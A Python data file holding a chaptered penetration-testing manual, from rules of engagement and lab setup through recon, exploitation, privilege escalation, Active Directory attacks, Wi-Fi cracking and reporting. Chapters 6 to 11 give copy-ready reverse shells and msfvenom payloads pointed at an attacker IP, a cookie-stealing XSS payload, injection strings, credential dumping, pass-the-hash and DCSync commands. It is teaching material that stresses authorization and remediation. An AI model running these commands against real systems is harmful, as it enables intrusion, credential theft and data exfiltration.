"""The Ethical Hacking Field Manual — a long-form, chaptered instructional manual.

Each entry is a Library article under the "Ethical Hacking" category and reads
like a chapter of a penetration-testing textbook: heavy on explanation and
copy-ready commands. Rendered with the app's markdown-ish renderer
(**bold**, `inline code`, ```fenced blocks```).

LEGAL: Every technique here is for systems you OWN or have WRITTEN authorization
to test. Unauthorized access is a crime in virtually every jurisdiction.
"""

ETHICAL_HACKING_MANUAL = [
    # ---------------------------------------------------------------- CH 1
    {
        "slug": "ehm-01-ethics-legal-roe",
        "category": "Ethical Hacking",
        "title": "EHM Ch.1 — Ethics, Law & Rules of Engagement",
        "summary": "The legal and ethical foundation every tester must internalize before running a single command.",
        "body": """**Why this chapter comes first**
A penetration test without authorization is a crime, not a career. The only thing separating an ethical hacker from a criminal is **written permission and scope**. Master this before any tooling.

**The core laws (know your region)**
- **USA:** Computer Fraud and Abuse Act (CFAA) — unauthorized access or exceeding authorized access is a federal offense.
- **UK:** Computer Misuse Act 1990.
- **EU:** Directive 2013/40/EU, plus national laws; GDPR governs any personal data you touch.
- **India:** Information Technology Act 2000, §43 & §66.
Ignorance is not a defense. When in doubt, do not test.

**Authorization: the paperwork that protects you**
Before testing you need a signed document that states:
1. **Scope** — exact IPs, domains, apps, accounts, and physical locations in-scope. Everything else is out-of-scope.
2. **Timeframe** — start/end dates and allowed testing hours.
3. **Rules of Engagement (RoE)** — what you may and may not do (e.g., no DoS, no social engineering, no production data exfiltration).
4. **Authorization signatory** — someone with legal authority over the systems.
5. **Emergency contacts** — who to call if you crash something or find an active breach.
6. **"Get out of jail" letter** — a signed authorization you carry during on-site work.

**Scope discipline**
- A domain in scope does **not** put its third-party SaaS in scope.
- A `/24` in scope does **not** include the hypervisor it runs on.
- Finding a path to an out-of-scope system = **stop and report**, do not pivot.

**Types of engagement**
- **Black box:** no prior knowledge — simulates an external attacker.
- **Grey box:** partial knowledge/credentials — efficient, realistic insider-ish test.
- **White box:** full access to source/architecture — deepest coverage.
- **Red team:** goal-oriented, stealthy, tests detection & response (blue team).
- **Purple team:** red + blue collaborate in real time.

**The hacker's code of conduct**
- Do no harm; minimize impact on production.
- Protect client data as if it were your own.
- Report everything you find, including out-of-scope accidental discoveries.
- Never retain client data after the engagement.
- Stay within scope, always.

**Responsible disclosure vs bug bounty**
- **Responsible disclosure:** privately report, give the vendor time to fix (often 90 days) before any public mention.
- **Bug bounty:** test only within the program's published scope and rules (e.g., HackerOne/Bugcrowd policy pages). Out-of-scope testing can void rewards and invite legal action.

**Before you continue**
If you do not have written authorization for a target, use intentionally vulnerable labs instead: **HackTheBox**, **TryHackMe**, **PortSwigger Web Security Academy**, **VulnHub**, **DVWA**, **OWASP Juice Shop**, **Metasploitable**. The rest of this manual assumes a lab or an authorized engagement.""",
    },

    # ---------------------------------------------------------------- CH 2
    {
        "slug": "ehm-02-lab-setup",
        "category": "Ethical Hacking",
        "title": "EHM Ch.2 — Building Your Hacking Lab",
        "summary": "Set up Kali/Parrot, vulnerable targets, networking, and a safe isolated environment.",
        "body": """**Goal:** a safe, isolated environment where you can break things legally.

**1. The attack host**
Use **Kali Linux** or **Parrot OS** in a VM (VirtualBox/VMware/UTM). Keep it updated:
```
sudo apt update && sudo apt full-upgrade -y
sudo apt install -y kali-linux-default   # full toolset (Kali)
```
Snapshot the clean VM so you can roll back after messy engagements.

**2. Vulnerable targets to practice on**
```
# Metasploitable 2/3 — deliberately vulnerable Linux
# DVWA (Damn Vulnerable Web App) via Docker:
docker run --rm -it -p 80:80 vulnerables/web-dvwa
# OWASP Juice Shop (modern JS app):
docker run --rm -p 3000:3000 bkimminich/juice-shop
```

**3. Network isolation (critical)**
Put attacker + targets on a **Host-Only** or **Internal** network so nothing leaks onto your real LAN or the internet.
- VirtualBox: Settings → Network → **Host-only Adapter**.
- Never bridge a vulnerable VM to your home network.

**4. Verify connectivity**
```
ip a                       # find your attacker IP (e.g. 192.168.56.101)
ping -c3 192.168.56.102    # the target
nmap -sn 192.168.56.0/24   # discover lab hosts
```

**5. Organize your engagement workspace**
```
mkdir -p ~/engagements/labX/{scans,loot,notes,screenshots,exploits}
cd ~/engagements/labX
```
Keep raw tool output in `scans/`, credentials/files in `loot/`, and running notes in `notes/`. Good notes become the report (Ch.12).

**6. Essential tooling checklist**
- Recon: `nmap`, `masscan`, `amass`, `subfinder`, `theHarvester`
- Web: `burpsuite`, `ffuf`, `gobuster`, `nikto`, `sqlmap`, `wpscan`
- Exploitation: `metasploit`, `searchsploit`, `msfvenom`
- Passwords: `hydra`, `john`, `hashcat`
- Post-ex: `linpeas`, `winpeas`, `pspy`, `chisel`, `proxychains`
- AD: `impacket`, `bloodhound`, `netexec` (nxc, successor to crackmapexec)

**7. Keep an offline copy of exploit-db**
```
searchsploit --update
searchsploit apache 2.4
```

**8. Logging your own actions**
Record your terminal so you can reconstruct exactly what you did:
```
script -a ~/engagements/labX/notes/terminal-$(date +%F).log
# ...work...  then 'exit' to stop recording
```
This protects you (proof you stayed in scope) and feeds your report.""",
    },

    # ---------------------------------------------------------------- CH 3
    {
        "slug": "ehm-03-recon-osint",
        "category": "Ethical Hacking",
        "title": "EHM Ch.3 — Reconnaissance & OSINT",
        "summary": "Passive and active intelligence gathering: the phase that makes every later phase easier.",
        "body": """**Recon = information advantage.** The more you know about the target, the fewer blind shots you take later. Split into **passive** (no packets to the target) and **active** (you touch the target).

**Passive recon (stealthy)**
```
whois target.com                         # registrar, dates, contacts
dig target.com any                       # DNS records
dig +short mx target.com                 # mail servers
host -t txt target.com                   # SPF/DKIM hints
```
**Certificate transparency** reveals subdomains without scanning:
```
curl -s "https://crt.sh/?q=%25.target.com&output=json" | jq -r '.[].name_value' | sort -u
```
**Search-engine / email harvesting:**
```
theHarvester -d target.com -b all
```
**Google dorks** (paste into a browser):
```
site:target.com filetype:pdf
site:target.com inurl:admin
intitle:"index of" site:target.com
```
Other passive sources: Shodan, Censys, LinkedIn (org chart), GitHub (leaked keys), Wayback Machine (old endpoints).

**GitHub secret hunting**
```
# clone a repo and scan its history for secrets
gitleaks detect --source ./repo -v
trufflehog git https://github.com/org/repo
```

**Active recon — subdomain enumeration**
```
subfinder -d target.com -all -silent | tee scans/subs.txt
amass enum -passive -d target.com >> scans/subs.txt
sort -u scans/subs.txt -o scans/subs.txt
```
Resolve and probe which are alive:
```
cat scans/subs.txt | httpx -silent -title -status-code -tech-detect | tee scans/live.txt
```
Screenshot everything for a quick visual triage:
```
gowitness scan file -f scans/live.txt
```

**Mapping the organization**
Build a picture of: domains & subdomains, IP ranges (ASN via `whois -h whois.radb.net`), technologies (Wappalyzer/`httpx -tech-detect`), employees & emails (for later password/social tests, if in scope), and exposed services.

**Deliverable of this phase**
A target map: in-scope hosts, their services, technologies, and any leaked data. This drives Ch.4 scanning. Save it in `notes/recon.md`.""",
    },

    # ---------------------------------------------------------------- CH 4
    {
        "slug": "ehm-04-scanning-enumeration",
        "category": "Ethical Hacking",
        "title": "EHM Ch.4 — Scanning & Enumeration",
        "summary": "Turn a list of hosts into a detailed map of open ports, services, versions and misconfigurations.",
        "body": """**Enumeration is where tests are won.** Most footholds come from a service you enumerated thoroughly, not from a flashy 0-day.

**Host discovery**
```
nmap -sn 10.10.10.0/24 -oA scans/ping-sweep     # who's alive
masscan 10.10.10.0/24 -p1-65535 --rate 1000     # fast port sweep (then verify with nmap)
```

**The staged nmap workflow**
```
# 1) Fast: all TCP ports, find what's open
nmap -p- --min-rate 2000 -T4 10.10.10.5 -oN scans/all-ports.txt

# 2) Deep: version + default scripts on the open ports
nmap -sVC -p 22,80,443,445 10.10.10.5 -oA scans/deep

# 3) UDP (slow but DNS/SNMP/TFTP live here)
sudo nmap -sU --top-ports 50 10.10.10.5 -oN scans/udp.txt
```
Flags explained: `-p-` all 65535 ports, `-sV` version detection, `-sC` default NSE scripts, `-A` aggressive (OS+scripts+traceroute), `-T4` timing, `-Pn` skip ping when ICMP blocked, `-oA` save all formats.

**Per-service enumeration playbook**
- **21 FTP:** `nmap --script ftp-anon`; try anonymous login.
- **22 SSH:** grab banner, check auth methods; weak creds later.
- **80/443 HTTP(S):** see Ch.7. Start with `whatweb`, `nikto -h`, directory brute (ffuf).
- **139/445 SMB:**
```
nxc smb 10.10.10.5 -u '' -p '' --shares          # null session shares
enum4linux-ng -A 10.10.10.5
smbclient -L //10.10.10.5/ -N
```
- **161 SNMP:**
```
snmpwalk -v2c -c public 10.10.10.5
onesixtyone -c community.txt 10.10.10.5
```
- **3306 MySQL / 5432 Postgres / 1433 MSSQL:** check default creds, version CVEs.
- **389/636 LDAP:** `ldapsearch -x -H ldap://10.10.10.5 -b "dc=target,dc=com"`.

**Web directory & vhost discovery**
```
ffuf -u https://10.10.10.5/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302,403
ffuf -u https://10.10.10.5/ -H "Host: FUZZ.target.com" -w subs.txt -fs 0   # vhost fuzzing
```

**Turn findings into leads**
For every service note: **version**, **default/weak creds possibility**, and **known CVEs**:
```
searchsploit "vsftpd 2.3.4"
nmap --script vuln 10.10.10.5
```
Output of this phase: a per-host service inventory with candidate vulnerabilities, feeding Ch.5/Ch.6.""",
    },

    # ---------------------------------------------------------------- CH 5
    {
        "slug": "ehm-05-vuln-analysis",
        "category": "Ethical Hacking",
        "title": "EHM Ch.5 — Vulnerability Analysis",
        "summary": "Prioritize what to exploit: mapping services to CVEs, scoring risk, and avoiding rabbit holes.",
        "body": """**From "open port" to "exploitable vulnerability."** This phase decides where to spend your limited time.

**Match services to known vulnerabilities**
```
searchsploit apache 2.4.49          # path traversal / RCE (CVE-2021-41773)
searchsploit -m 50383               # copy a specific exploit locally
nmap --script vuln 10.10.10.5       # NSE vuln scripts
```
Cross-reference versions against **NVD/CVE**, vendor advisories, and exploit-db. Note the **CVE ID** and whether a public PoC exists.

**Automated scanners (use with care)**
- **Nikto:** quick web server misconfig/known-file scan.
```
nikto -h https://10.10.10.5 -o scans/nikto.txt
```
- **Nuclei:** template-based, huge community ruleset.
```
nuclei -u https://10.10.10.5 -o scans/nuclei.txt
nuclei -l scans/live.txt -severity critical,high
```
- **OpenVAS/Nessus:** full network vuln scanners (heavy; authorized nets only).
Scanners produce **false positives** — always verify manually before reporting.

**Scoring risk with CVSS 3.1**
Each finding gets a vector and score (0–10):
- **Attack Vector (AV):** Network > Adjacent > Local > Physical
- **Attack Complexity (AC):** Low is worse
- **Privileges Required (PR) / User Interaction (UI)**
- **Impact:** Confidentiality / Integrity / Availability
Severity bands: 0.1–3.9 Low, 4.0–6.9 Medium, 7.0–8.9 High, 9.0–10 Critical. Report the vector string, e.g. `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`.

**Prioritization: the exploit shortlist**
Rank candidates by: (1) likelihood of success, (2) impact, (3) stealth/stability, (4) reversibility. Prefer:
- Unauthenticated RCE on exposed services (highest value).
- Default/weak credentials (fast, reliable).
- Known-exploitable versions with stable public PoCs.
Avoid: anything that risks crashing production (memory-corruption exploits on live boxes) unless RoE permits.

**Avoid rabbit holes**
Timebox each lead (e.g., 30–45 min). If a path shows no progress and no new info, move on and return later. Document dead ends so you (and the report) know what was tested.

**Deliverable**
A prioritized exploit shortlist: `host:port → vulnerability → CVE/PoC → CVSS → plan`. This drives Ch.6.""",
    },

    # ---------------------------------------------------------------- CH 6
    {
        "slug": "ehm-06-exploitation",
        "category": "Ethical Hacking",
        "title": "EHM Ch.6 — Exploitation & Gaining Access",
        "summary": "Turn a vulnerability into a shell: Metasploit, manual exploits, payloads, and catching reverse shells.",
        "body": """**The goal of this phase is a reliable foothold** — a shell or valid session on an in-scope host — with minimal damage.

**Catch a shell first (always have a listener ready)**
```
# Netcat listener
nc -lvnp 4444
# Metasploit multi-handler (more robust, supports meterpreter)
msfconsole -q -x "use exploit/multi/handler; set payload linux/x64/shell_reverse_tcp; set LHOST 10.10.14.2; set LPORT 4444; run"
```

**Reverse shell one-liners (run on the target via the vuln)**
```
bash -i >& /dev/tcp/10.10.14.2/4444 0>&1
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.10.14.2",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/bash","-i"])'
```
Generate cross-platform payloads with **msfvenom**:
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.2 LPORT=4444 -f exe -o shell.exe
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.10.14.2 LPORT=4444 -f elf -o shell.elf
msfvenom -p php/reverse_php LHOST=10.10.14.2 LPORT=4444 -f raw -o shell.php
```

**Metasploit exploitation flow**
```
msfconsole -q
search type:exploit apache 2.4.49
use exploit/multi/http/apache_normalize_path_rce
show options
set RHOSTS 10.10.10.5
set LHOST 10.10.14.2
check          # when supported, verify vulnerable before firing
exploit
sessions -l    # list shells
sessions -i 1  # interact
```

**Manual exploitation (when MSF has no module)**
```
searchsploit -m 50383            # grab the PoC
less 50383.py                    # READ it before running — never run blind
python3 50383.py 10.10.10.5 "id" # adapt target/LHOST/command as needed
```
Always read exploit source first: some public PoCs are backdoored.

**Upgrade a dumb shell to a proper TTY**
```
python3 -c 'import pty; pty.spawn("/bin/bash")'
# then: Ctrl-Z
stty raw -echo; fg
export TERM=xterm
```
This gives you tab-completion, arrow keys, and job control.

**Stability & stealth**
- Prefer stable exploits; note if an exploit can crash the service (report it, do not spam it).
- Keep LPORTs consistent and documented.
- Clean up uploaded payloads during the engagement and list them in the report.

**Proof of access (for the report)**
Capture a screenshot of `id`/`whoami`, the hostname, and a non-sensitive proof file. Do **not** exfiltrate real customer data — a hash of a file or a redacted screenshot proves access without harm.""",
    },

    # ---------------------------------------------------------------- CH 7
    {
        "slug": "ehm-07-web-app-hacking",
        "category": "Ethical Hacking",
        "title": "EHM Ch.7 — Web Application Hacking (OWASP)",
        "summary": "The OWASP Top 10 in practice: SQLi, XSS, IDOR, SSRF, auth flaws, and the Burp workflow.",
        "body": """**The web is the biggest attack surface.** Master Burp Suite and the OWASP Top 10.

**Burp Suite workflow**
1. Set browser proxy to `127.0.0.1:8080`; install Burp's CA cert for HTTPS.
2. **Proxy → Intercept** to capture requests; send interesting ones to **Repeater** (manual tampering) and **Intruder** (fuzzing).
3. Map the app in **Target → Site map**.

**A03 Injection — SQL injection**
```
' OR '1'='1 -- -                      # classic auth bypass probe
' UNION SELECT NULL,version() -- -     # enumerate columns/data
sqlmap -u "https://t/item?id=1" --batch --dbs
sqlmap -u "https://t/item?id=1" -D shop -T users --dump
sqlmap -r request.txt --batch --level 5 --risk 3   # from a saved Burp request
```
Fix: parameterized queries / prepared statements.

**A03 — Cross-Site Scripting (XSS)**
```
'><script>alert(document.domain)</script>     # reflected probe
"><img src=x onerror=fetch('//10.10.14.2/'+document.cookie)>  # impact PoC (lab)
```
Types: reflected, stored, DOM. Fix: context-aware output encoding + CSP.

**A01 — Broken Access Control / IDOR**
Change identifiers and replay as a different (or no) user:
```
GET /api/v1/orders/1041   ->   change to 1042
GET /api/v1/users/5/profile
```
Test vertical (user→admin) and horizontal (userA→userB) escalation. Fix: server-side authorization per object.

**A10 — SSRF**
```
url=http://169.254.169.254/latest/meta-data/   # cloud metadata
url=http://127.0.0.1:6379/                      # internal services
```
Fix: allow-list outbound hosts, block link-local, use IMDSv2.

**A07 — Authentication flaws**
- Username enumeration via different error messages/timing.
- Weak lockout → password spraying (Ch.8).
- JWT abuse: `alg:none`, weak HMAC secret.
```
jwt_tool <token> -C -d wordlist.txt      # crack weak HMAC
```

**File upload → RCE**
```
shell.php.jpg         # double extension
Content-Type: image/png + php payload    # MIME spoof
```
Browse to the uploaded file to execute. Fix: validate content, randomize names, store outside webroot.

**Command injection**
```
; id        | whoami        `id`       $(sleep 5)   # blind timing test
```

**Content discovery & tech-specific**
```
ffuf -u https://t/FUZZ -w raft-medium-directories.txt -e .php,.bak,.zip -mc all -fc 404
wpscan --url https://t --enumerate vp,u --api-token <TOKEN>   # WordPress
```

**Deliverable**
Each web finding with: request/response evidence, impact, reproduction steps, CVSS, and a concrete fix (Ch.12).""",
    },

    # ---------------------------------------------------------------- CH 8
    {
        "slug": "ehm-08-password-attacks",
        "category": "Ethical Hacking",
        "title": "EHM Ch.8 — Password & Credential Attacks",
        "summary": "Online vs offline attacks, wordlists & rules, hash identification, and cracking with John & Hashcat.",
        "body": """**Credentials are the master key.** Two families: **online** (against a live service) and **offline** (against captured hashes).

**Online attacks with Hydra**
```
hydra -l admin -P rockyou.txt ssh://10.10.10.5
hydra -L users.txt -P pass.txt ftp://10.10.10.5
hydra -l admin -P pass.txt 10.10.10.5 http-post-form \\
  "/login:user=^USER^&pass=^PASS^:F=incorrect"
```
Online = noisy and lockout-prone. Go **slow** (`-t 4`) and respect lockout policy. Prefer **password spraying** (one password, many users) to avoid lockouts:
```
nxc smb 10.10.10.0/24 -u users.txt -p 'Spring2026!' --continue-on-success
```

**Wordlists & rules**
```
# rockyou (classic)
gunzip -k /usr/share/wordlists/rockyou.txt.gz
# generate targeted wordlists
cewl https://target.com -m 6 -w scans/cewl.txt         # from site content
crunch 8 8 -t Pass%%%% -o crunch.txt                   # patterned
```
Mangling rules turn `password` into `P@ssw0rd!`:
```
hashcat --stdout -r /usr/share/hashcat/rules/best64.rule wordlist.txt | head
```

**Identify the hash first**
```
hashid '5f4dcc3b5aa765d61d8327deb882cf99'
hash-identifier
```

**Offline cracking — John the Ripper**
```
john --format=NT --wordlist=rockyou.txt hashes.txt
john --show hashes.txt
unshadow /etc/passwd /etc/shadow > unshadowed.txt && john unshadowed.txt
```

**Offline cracking — Hashcat (GPU, fast)**
Common modes: `0` MD5, `100` SHA1, `1000` NTLM, `1800` sha512crypt, `3200` bcrypt, `13100` Kerberoast TGS, `22000` WPA2.
```
hashcat -m 1000 -a 0 ntlm.txt rockyou.txt                     # dict
hashcat -m 1000 -a 0 ntlm.txt rockyou.txt -r best64.rule       # dict+rules
hashcat -m 1000 -a 3 ntlm.txt ?u?l?l?l?l?d?d?d                  # mask/brute
hashcat -m 22000 wpa.hc22000 rockyou.txt                       # WPA2
hashcat --show -m 1000 ntlm.txt                                # show cracked
```
Mask charsets: `?l` a-z, `?u` A-Z, `?d` 0-9, `?s` symbols, `?a` all.

**Where hashes come from**
- Linux: `/etc/shadow` (need root).
- Windows: SAM/LSASS, `secretsdump.py` via impacket, mimikatz.
- Web apps: dumped DB tables (Ch.7 SQLi).
- Network: captured NTLMv2 (responder), WPA2 handshakes (Ch.11).

**Reporting angle**
Report weak-password **prevalence** (e.g., "37% cracked in 10 minutes") and recommend: length ≥ 14, passphrases, MFA, and breached-password blocking.""",
    },

    # ---------------------------------------------------------------- CH 9
    {
        "slug": "ehm-09-privesc-post-exploitation",
        "category": "Ethical Hacking",
        "title": "EHM Ch.9 — Post-Exploitation & Privilege Escalation",
        "summary": "From low-priv shell to root/SYSTEM: enumeration scripts, SUID, sudo, cron, kernel, and Windows paths.",
        "body": """**You have a shell. Now become root/SYSTEM** and establish situational awareness — without breaking anything.

**First 60 seconds on any box**
```
id; whoami; hostname
uname -a                 # kernel (Linux)
ip a; cat /etc/hosts     # networking
ps aux --forest          # running processes
sudo -n -l               # sudo rights without password
```

**Automated Linux enumeration**
```
# Transfer linpeas
python3 -m http.server 8000      # on attacker, serving linpeas.sh
curl http://10.10.14.2:8000/linpeas.sh | sh | tee loot/linpeas.txt
# pspy watches processes/cron without root
./pspy64
```

**Common Linux privesc vectors**
- **sudo misconfig:** `sudo -l` shows a binary you can abuse — check **GTFOBins**.
```
sudo vim -c ':!/bin/sh'        # example GTFOBins escape
```
- **SUID binaries:**
```
find / -perm -4000 -type f 2>/dev/null
# abuse via GTFOBins (e.g. find, nmap --interactive, cp)
```
- **Writable /etc/passwd:** add a root user with a known hash.
- **Cron jobs** running writable scripts as root (spot with pspy).
- **Capabilities:** `getcap -r / 2>/dev/null` (e.g. `cap_setuid` on python).
- **Kernel exploits:** last resort (can crash the box); match `uname -r` to a known CVE.

**Windows privilege escalation**
```
whoami /priv                      # look for SeImpersonate/SeBackup
systeminfo                         # patch level for kernel exploits
# Automated:
.\\winPEASx64.exe
```
Vectors: unquoted service paths, weak service permissions (`sc config`), **AlwaysInstallElevated**, stored creds (`cmdkey /list`), token impersonation (Potato family with SeImpersonate), DLL hijacking.

**Credential looting**
```
# Linux
cat ~/.ssh/id_rsa  ~/.bash_history
grep -RIn -e password -e secret /var/www 2>/dev/null
# Windows
reg save HKLM\\SAM sam.save && reg save HKLM\\SYSTEM system.save
secretsdump.py -sam sam.save -system system.save LOCAL
```

**Persistence (only if RoE allows, always documented & removed)**
- SSH key in `authorized_keys`, a cron/systemd timer, a new user, or a scheduled task. Record every artifact you create so you can clean it up and list it in the report.

**Situational awareness for pivoting (Ch.10)**
```
arp -a; ip neigh           # neighbors
ss -tulnp                  # internal listeners
cat /etc/hosts; cat /etc/resolv.conf
```
Note internal subnets reachable only from this host — that is your pivot path.""",
    },

    # ---------------------------------------------------------------- CH 10
    {
        "slug": "ehm-10-lateral-movement-ad",
        "category": "Ethical Hacking",
        "title": "EHM Ch.10 — Lateral Movement & Active Directory",
        "summary": "Pivoting through networks and attacking Active Directory: enumeration, Kerberoasting, and movement.",
        "body": """**Most enterprise compromises are an Active Directory story.** After a foothold, you enumerate AD, harvest credentials, and move toward Domain Admin.

**Pivoting / tunneling into internal subnets**
```
# SSH dynamic SOCKS proxy through a compromised host
ssh -D 1080 user@10.10.10.5
# chisel reverse SOCKS (no SSH needed)
# attacker:
./chisel server -p 8000 --reverse
# victim:
./chisel client 10.10.14.2:8000 R:socks
# route tools through it
proxychains nmap -sT -Pn 172.16.0.0/24
```
Edit `/etc/proxychains4.conf` → `socks5 127.0.0.1 1080`.

**AD enumeration (authenticated, low-priv is enough)**
```
# netexec (nxc) — the swiss army knife
nxc smb 172.16.0.10 -u jdoe -p 'Passw0rd' --users --groups --shares
# enumerate domain with ldapdomaindump
ldapdomaindump -u 'CORP\\jdoe' -p 'Passw0rd' 172.16.0.10
```

**BloodHound — find the attack path to DA**
```
# collect with the python ingestor
bloodhound-python -u jdoe -p 'Passw0rd' -d corp.local -ns 172.16.0.10 -c All
# load the .json into the BloodHound GUI and run
#   "Shortest paths to Domain Admins"
```

**Kerberoasting (crack service-account passwords)**
```
GetUserSPNs.py corp.local/jdoe:'Passw0rd' -dc-ip 172.16.0.10 -request -outputfile tgs.hash
hashcat -m 13100 tgs.hash rockyou.txt
```

**AS-REP roasting (accounts without pre-auth)**
```
GetNPUsers.py corp.local/ -usersfile users.txt -no-pass -dc-ip 172.16.0.10
hashcat -m 18200 asrep.hash rockyou.txt
```

**Credential reuse / pass-the-hash movement**
```
nxc smb 172.16.0.0/24 -u administrator -H <NTLMHASH> --local-auth   # spray a hash
psexec.py corp.local/administrator@172.16.0.20 -hashes :<NTLMHASH>   # exec as admin
evil-winrm -i 172.16.0.20 -u administrator -H <NTLMHASH>            # WinRM shell
```

**Dumping domain creds (after DA / DCSync rights)**
```
secretsdump.py corp.local/administrator@172.16.0.10 -just-dc-ntlm   # DCSync
```
This yields the **krbtgt** hash → Golden Ticket (document carefully; extremely powerful, note in report and recommend krbtgt rotation).

**Key AD hardening recommendations (for the report)**
- Long, random service-account passwords or **gMSA**.
- Enable Kerberos pre-auth for all accounts.
- Tier-0 isolation, LAPS for local admin, disable NTLM where possible, monitor for DCSync.""",
    },

    # ---------------------------------------------------------------- CH 11
    {
        "slug": "ehm-11-wireless",
        "category": "Ethical Hacking",
        "title": "EHM Ch.11 — Wireless Network Attacks",
        "summary": "Auditing Wi-Fi: monitor mode, capturing WPA2 handshakes, PMKID, and cracking — on authorized networks only.",
        "body": """**Wireless testing requires a card that supports monitor mode + injection** (e.g., Alfa AWUS036ACH). Test only networks you own or are authorized to assess.

**1. Enable monitor mode**
```
sudo airmon-ng check kill        # stop interfering processes
sudo airmon-ng start wlan0       # creates wlan0mon
iwconfig                         # confirm 'Mode:Monitor'
```

**2. Survey the airspace**
```
sudo airodump-ng wlan0mon
# note the target BSSID (AP MAC), CH (channel), and associated clients
```

**3. Focused capture of one AP**
```
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w loot/cap wlan0mon
```
Leave this running; you are waiting to capture the 4-way handshake.

**4. Force a handshake (deauth a client)**
```
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c <CLIENT_MAC> wlan0mon
```
When airodump shows `WPA handshake: AA:BB:...`, you have it.

**5. PMKID attack (no client needed, modern)**
```
sudo hcxdumptool -i wlan0mon -o loot/pmkid.pcapng --enable_status=1
hcxpcapngtool -o loot/hash.hc22000 loot/pmkid.pcapng
```

**6. Crack offline**
```
# convert handshake for hashcat
hcxpcapngtool -o loot/wpa.hc22000 loot/cap-01.cap
hashcat -m 22000 loot/wpa.hc22000 rockyou.txt
# or with aircrack
aircrack-ng -w rockyou.txt loot/cap-01.cap
```

**7. Other wireless findings to check**
- **WPS** enabled → `reaver`/`bully` PIN attacks.
- **Open / captive-portal** networks → evil-twin risk (only simulate if RoE allows).
- **WPA2-Enterprise** → test for weak EAP, rogue RADIUS (`eaphammer`).
- **Rogue APs / misconfigured guest isolation.**

**8. Restore your card**
```
sudo airmon-ng stop wlan0mon
sudo systemctl restart NetworkManager
```

**Reporting angle**
Report: SSID/BSSID (redact as needed), whether the PSK was crackable and how fast, WPS exposure, and recommendations — WPA3 where possible, long random PSKs (≥ 20 chars), 802.1X with certificate validation, client isolation, and disabling WPS.""",
    },

    # ---------------------------------------------------------------- CH 12
    {
        "slug": "ehm-12-reporting",
        "category": "Ethical Hacking",
        "title": "EHM Ch.12 — Reporting & Remediation",
        "summary": "The deliverable that pays: structure, severity, evidence, remediation, and retesting. A test without a report is a break-in.",
        "body": """**The report is the product.** Clients pay for actionable findings, not for your shell count. A great report is clear to executives and precise for engineers.

**Report structure**
1. **Executive Summary** — non-technical. Overall risk posture, number of findings by severity, business impact, and the top 3 things to fix. One page.
2. **Scope & Methodology** — what was tested, when, how (black/grey/white), tools, and any limitations.
3. **Findings** — one section per issue (see template below), ordered by severity.
4. **Narrative / Attack Path** — the story: how you went from zero to Domain Admin. Great for red-team value.
5. **Remediation Roadmap** — prioritized, with quick wins vs strategic fixes.
6. **Appendices** — raw evidence, tool output, cracked-password stats (redacted).

**Per-finding template**
```
Title:            SQL Injection in /item endpoint
Severity:         Critical  (CVSS 9.8  AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)
Affected:         https://app.target.com/item?id=
Summary:          The id parameter is concatenated into a SQL query,
                  allowing full database read/write.
Reproduction:     1) Send: GET /item?id=1' ...
                  2) Observe DB error / data returned
                  3) sqlmap -u "..." --dump
Evidence:         [screenshot], [request/response]
Impact:           Full disclosure of 240k customer records; auth bypass.
Remediation:      Use parameterized queries; apply least-privilege DB user;
                  add WAF as defense-in-depth.
References:        CWE-89; OWASP A03:2021
```

**Severity discipline (CVSS 3.1)**
Score consistently. Don't inflate (loses trust) or downplay (loses clients). Include the vector string so engineers can see your reasoning. Pair technical severity with **business context** (a Medium on the payment system can matter more than a High on a brochure site).

**Writing remediation that gets done**
- Be specific: "Use prepared statements in `ItemRepository.findById`," not "fix SQLi."
- Give the quick fix **and** the root-cause fix.
- Separate "fix now" (criticals) from "fix this quarter."
- Where relevant, provide secure code snippets.

**Evidence hygiene**
- Redact real PII; prove access without exfiltrating customer data.
- Timestamp everything; keep your terminal logs (Ch.2) as backing evidence.
- Store the report encrypted; delete client data after delivery per contract.

**Retesting**
After the client remediates, retest **only the fixed findings** and issue a delta report marking each as Resolved / Partially Resolved / Not Fixed. This closes the engagement loop and is often where repeat business comes from.

**Soft skills that separate pros**
- Debrief the client live; walk engineers through the attack path.
- Frame findings as risk-reduction, not blame.
- Teach: a finding the team understands won't recur.

**You've completed the Field Manual.** Recon → Scan → Analyze → Exploit → Escalate → Move → Report. Practice the whole chain end-to-end in the Academy labs, and always — authorization first.""",
    },
]
